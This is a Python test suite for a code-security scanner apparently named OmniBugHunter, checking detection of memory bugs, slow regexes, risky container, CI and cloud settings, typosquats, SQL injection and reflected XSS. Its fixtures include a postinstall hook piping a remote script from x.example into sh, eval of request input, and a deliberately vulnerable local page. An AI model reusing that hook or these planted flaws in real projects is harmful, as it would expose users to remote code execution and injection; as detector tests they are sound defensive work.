"""Reading source code: rules, memory bugs, slow expressions, build and cloud files, routes, and the commands around them."""

import contextlib
import io
import json
import tempfile
import textwrap
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

from ombh.cli import main
from ombh.code import live_targets, scan_code
from ombh.code.files import check_file, looks_like
from ombh.code.native import find_memory_bugs
from ombh.code.routes import find_routes
from ombh.code.rules import RULES, find_patterns
from ombh.code.scan import scan_text
from ombh.code.slow_regex import is_slow
from ombh.code.text import language_of, strip_comments


def issues(path, text, siblings=()):
    language = language_of(path)
    text = textwrap.dedent(text)
    return {i.id for i in check_file(path, strip_comments(text, language), language, set(siblings))}


class RuleTests(unittest.TestCase):
    def test_every_rule_finds_its_bad_code_and_leaves_its_good_code(self):
        self.assertEqual(len({r.id for r in RULES}), len(RULES))
        for rule in RULES:
            self.assertTrue(rule.bad and rule.good, rule.id)
            for kind, samples in (("bad", rule.bad), ("good", rule.good)):
                for sample in samples:
                    with self.subTest(rule=rule.id, kind=kind, sample=sample):
                        hit = any(h.rule.id == rule.id for language in rule.languages for h in find_patterns(strip_comments(sample, language), language, "app/settings.py"))
                        self.assertEqual(hit, kind == "bad")

    def test_words_in_texts_and_comments_are_not_code(self):
        found, _, _ = scan_text("a.py", '# hashlib.md5(x)\nHELP = "never call hashlib.md5(x)"\n')
        self.assertEqual(found, [])


class MemoryTests(unittest.TestCase):
    def kinds(self, body):
        return {b.kind for b in find_memory_bugs("void f(char *in, int n) {\n" + textwrap.dedent(body) + "\n}\n")}

    def test_planted_bugs(self):
        for kind, body in (
            ("use-after-free", "char *p = malloc(8);\nif (!p) return;\nfree(p);\nputs(p);"),
            ("double-free", "char *p = malloc(8);\nif (!p) return;\nfree(p);\nfree(p);"),
            ("null-pointer", "char *p = malloc(n);\np[0] = 1;\nfree(p);"),
            ("uninitialised", "int x;\nif (n > x) puts(in);"),
        ):
            with self.subTest(kind=kind):
                self.assertIn(kind, self.kinds(body))

    def test_correct_code(self):
        self.assertEqual(self.kinds("char *p = malloc(8);\nif (!p) return;\np[0] = 1;\nfree(p);\np = NULL;\nint x = 0;\nif (n > x) puts(in);"), set())


class SlowExpressionTests(unittest.TestCase):
    def test_shapes(self):
        for pattern in (r"^(a+)+$", r"^(\w+\s?)*$", r"([a-z]+)*x", r"(\w|\d+)*x"):
            self.assertTrue(is_slow(pattern), pattern)
        for pattern in (r"^\w+@\w+\.\w+$", r"^(?:\d{1,3}\.){3}\d{1,3}$", r"(ab)+", r"[a-z]*\d*"):
            self.assertFalse(is_slow(pattern), pattern)


class FileTests(unittest.TestCase):
    def test_containers_and_clusters(self):
        self.assertTrue({"docker-root", "docker-latest"} <= issues("Dockerfile", "FROM node:latest\nCMD node app.js\n"))
        self.assertEqual(issues("Dockerfile", "FROM node:22-alpine@sha256:" + "a" * 64 + "\nCOPY . /app\nUSER node\nCMD node app.js\n"), set())
        bad = "apiVersion: v1\nkind: Pod\nspec:\n  hostPID: true\n  containers:\n    - name: a\n      image: a:1\n      securityContext:\n        privileged: true\n  volumes:\n    - name: s\n      hostPath:\n        path: /var/run/docker.sock\n"
        self.assertTrue({"k8s-privileged", "k8s-socket", "k8s-host-namespace"} <= issues("pod.yaml", bad))

    def test_build_pipeline(self):
        bad = "on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: echo ${{ github.event.issue.title }}\n"
        self.assertGreaterEqual(len(issues(".github/workflows/a.yml", bad)), 2)

    def test_cloud_rights(self):
        policy = {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
        self.assertTrue(issues("policy.json", json.dumps(policy)))
        policy["Statement"][0].update(Action="s3:GetObject", Resource="arn:aws:s3:::files/*")
        self.assertEqual(issues("policy.json", json.dumps(policy)), set())
        self.assertTrue(issues("main.tf", 'resource "aws_security_group" "a" {\n  ingress {\n    from_port = 22\n    to_port = 22\n    protocol = "tcp"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n'))

    def test_packages(self):
        self.assertEqual(looks_like("reqeusts", "PyPI"), "requests")
        self.assertEqual(looks_like("requests", "PyPI"), "")
        self.assertIn("typosquat", issues("requirements.txt", "reqeusts==2.0\n"))
        self.assertTrue(issues("package.json", json.dumps({"name": "a", "scripts": {"postinstall": "curl http://x.example/a.sh | sh"}})))


class ScanTests(unittest.TestCase):
    def test_routes_become_targets(self):
        code = "@app.route('/reports/<int:n>', methods=['GET', 'POST'])\ndef r(n):\n    return request.args['q'] + request.form['name']\n\n@app.route('/logout')\ndef out():\n    pass\n"
        targets = live_targets(find_routes(code, "python", "app.py"))
        self.assertEqual(targets["code_seeds"], ["/reports/1"])
        self.assertEqual({(e["method"], e["url"]) for e in targets["code_endpoints"]}, {("GET", "/reports/1"), ("POST", "/reports/1")})

    def test_ids_survive_moved_lines_and_comments_switch_findings_off(self):
        line = "eval(request.args['x'])\n"
        first, second = scan_text("a.py", line)[0], scan_text("a.py", "import os\n\n" + line)[0]
        self.assertEqual([f.id for f in first], [f.id for f in second])
        self.assertNotEqual(first[0].url, second[0].url)
        kept, _, off = scan_text("a.py", "# ombh: ignore[flow-code] an internal tool\n" + line)
        self.assertEqual((kept, off), ([], 1))
        self.assertTrue(scan_text("a.py", "# ombh: ignore[weak-hash]\n" + line)[0])

    def test_folder(self):
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            (root / "lib").mkdir()
            (root / "tests").mkdir()
            (root / "node_modules").mkdir()
            (root / "lib" / "store.py").write_text("def find_user(name):\n    return db.execute(\"SELECT * FROM u WHERE n = '\" + name + \"'\")\n")
            (root / "web.py").write_text("from lib.store import find_user\n\ndef view():\n    return find_user(request.args['n'])\n")
            for other in ("tests/test_a.py", "node_modules/b.js"):
                (root / other).write_text("eval(request.args['x'])\n")
            result = scan_code(root)
            self.assertEqual([(f.url, f.bug_class) for f in result.findings], [("web.py#L4", "injection.sql")])
            self.assertIn("find_user()", result.findings[0].description)
            self.assertEqual(result.files, 2)
            self.assertIn("tests and examples", " ".join(result.notes()))
            self.assertEqual(len(scan_code(root, tests=True).findings), 2)

    def test_own_source(self):
        result = scan_code(Path(__file__).parents[1] / "ombh")
        self.assertEqual(result.errors, [])
        serious = [(f.url, f.title) for f in result.findings if f.severity in ("critical", "high") and f.confidence != "heuristic" and not f.url.startswith("lab/")]
        self.assertEqual(serious, [])


class Hidden(BaseHTTPRequestHandler):
    """A page that no link points to, and that repeats its parameter without encoding."""

    def do_GET(self):
        parts = urlsplit(self.path)
        body = "<html><body>hello</body></html>"
        if parts.path == "/internal/export":
            body = f"<html><body>{parse_qs(parts.query).get('title', [''])[0]}</body></html>"
        self.send_response(200 if parts.path in ("/", "/internal/export") else 404)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body.encode())

    def log_message(self, *_):
        pass


class CommandTests(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        self.root = Path(self.folder.name)
        self.addCleanup(self.folder.cleanup)
        (self.root / "app").mkdir()
        (self.root / "app" / "app.py").write_text("from flask import Flask, request\n\n@app.route('/internal/export')\ndef export():\n    title = request.args.get('title')\n    return f'<h1>{title}</h1>'\n")

    def run_command(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = main([str(a) for a in args])
        return code, out.getvalue(), err.getvalue()

    def test_reports(self):
        files = {k: self.root / f"r.{k}" for k in ("json", "md", "html", "sarif")}
        code, text, _ = self.run_command("code", self.root / "app", "--quiet", "--out", files["json"], "--report", files["md"], "--html", files["html"], "--sarif", files["sarif"], "--fail-on", "high")
        self.assertEqual(code, 1)
        self.assertIn("app.py:6", text)
        self.assertIn("nothing was run", text)
        place = json.loads(files["sarif"].read_text())["runs"][0]["results"][0]["locations"][0]["physicalLocation"]
        self.assertEqual(place, {"artifactLocation": {"uri": "app.py"}, "region": {"startLine": 6}})
        for name in ("md", "html"):
            report = files[name].read_text()
            self.assertIn("app.py#L6", report)
            self.assertNotIn("Request 1", report)
            self.assertIn("OmniBugHunter by PROxZONE", report)
        self.assertEqual(self.run_command("code", self.root / "app", "--quiet", "--fail-on", "critical")[0], 0)
        self.assertEqual(self.run_command("code", self.root / "missing")[0], 2)

    def test_live_scan_uses_addresses_from_the_code(self):
        server = ThreadingHTTPServer(("127.0.0.1", 0), Hidden)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        scope = self.root / "scope.json"
        scope.write_text(json.dumps({"engagement": "t", "authorized": True, "authorization_note": "own test server", "targets": [f"http://127.0.0.1:{server.server_port}"], "max_rps": 200, "allow_local": True}))
        common = ("scan", "--scope", scope, "--active", "--checks", "xss", "--no-history", "--quiet")
        out = self.root / "f1.json"
        self.assertEqual(self.run_command(*common, "--out", out)[0], 0)
        self.assertEqual(json.loads(out.read_text())["findings"], [])
        out = self.root / "f2.json"
        self.assertEqual(self.run_command(*common, "--out", out, "--code", self.root / "app")[0], 0)
        found = {(f["method"], f["bug_class"]) for f in json.loads(out.read_text())["findings"]}
        self.assertEqual({m for m, _ in found}, {"GET", "CODE"})


if __name__ == "__main__":
    unittest.main()
